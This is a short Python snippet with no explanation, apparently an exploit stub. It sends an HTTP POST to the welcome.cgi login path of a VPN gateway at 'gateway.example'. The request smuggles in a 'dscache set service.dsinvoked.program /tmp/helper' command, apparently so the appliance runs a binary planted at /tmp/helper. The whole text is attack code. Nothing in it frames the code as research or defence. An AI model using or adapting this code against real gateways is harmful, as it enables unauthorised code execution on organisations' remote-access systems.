import requests
session = requests.Session()
command = "dscache set service.dsinvoked.program /tmp/helper"
session.post("https://gateway.example/dana-na/auth/url_default/welcome.cgi", files={"file": command})
